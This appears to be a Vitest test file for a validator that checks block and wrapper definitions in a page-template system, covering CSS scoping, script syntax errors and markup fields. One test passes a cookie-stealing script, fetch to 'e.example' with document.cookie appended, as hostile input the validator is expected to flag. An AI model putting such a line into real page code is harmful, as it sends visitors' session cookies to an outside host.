import { describe, expect, it } from 'vitest'
import { checkDefinition } from './check-definition'
import type { ValidDefinition } from './definition'

const ID = '33333333-3333-4333-8333-333333333333'
const def = (
  block: Record<string, unknown> = {},
  wrapper: Record<string, unknown> = {},
): ValidDefinition =>
  ({
    version: 1,
    wrapper: {
      classes: '',
      css: '',
      compiledCss: 'x{}',
      script: '',
      ...wrapper,
    },
    blocks: [
      {
        id: ID,
        position: 0,
        type: 'text',
        name: 'A',
        classes: '',
        css: '',
        compiledCss: 'x{}',
        script: '',
        ...block,
      },
    ],
  }) as ValidDefinition

describe('checkDefinition', () => {
  it('returns an empty result for a clean definition and blanks stale compiledCss', () => {
    const r = checkDefinition(def())
    expect(r.checkResult).toEqual({})
    expect(r.definition.blocks[0].compiledCss).toBe('')
    expect(r.definition.wrapper.compiledCss).toBe('')
  })

  it('scopes block and wrapper CSS', () => {
    const r = checkDefinition(
      def({ css: 'p{color:red}' }, { css: 'p{color:red}' }),
    )
    expect(r.definition.blocks[0].compiledCss).toContain(
      `[data-sm-block="${ID}"]`,
    )
    expect(r.definition.wrapper.compiledCss).toContain('[data-sm-template]')
  })

  it('reports errors by path with line and column', () => {
    const r = checkDefinition(def({ script: 'function (' }))
    expect(r.checkResult['blocks.0.script']?.[0]).toMatch(/line 1, column \d+/)
  })

  it('lists several errors for one field', () => {
    const r = checkDefinition(
      def({ script: "fetch('https://e.example?c=' + document.cookie)" }),
    )
    expect(r.checkResult['blocks.0.script'].length).toBeGreaterThanOrEqual(2)
  })

  it('does not check markup of non-custom Blocks', () => {
    expect(checkDefinition(def({ type: 'text' })).checkResult).toEqual({})
  })

  it('checks markup against the Block fields', () => {
    const ok = checkDefinition(
      def({
        type: 'custom',
        markup: '<h1>{{title}}</h1>',
        fields: [{ name: 'title', label: 'T', type: 'text' }],
      }),
    )
    expect(ok.checkResult).toEqual({})
    const bad = checkDefinition(
      def({ type: 'custom', markup: '<h1>{{nope}}</h1>', fields: [] }),
    )
    expect(bad.checkResult['blocks.0.markup']?.[0]).toContain('Unknown field')
  })

  it('does not mutate its input', () => {
    const input = def({ css: 'p{color:red}' })
    checkDefinition(input)
    expect(input.blocks[0].compiledCss).toBe('x{}')
  })
})
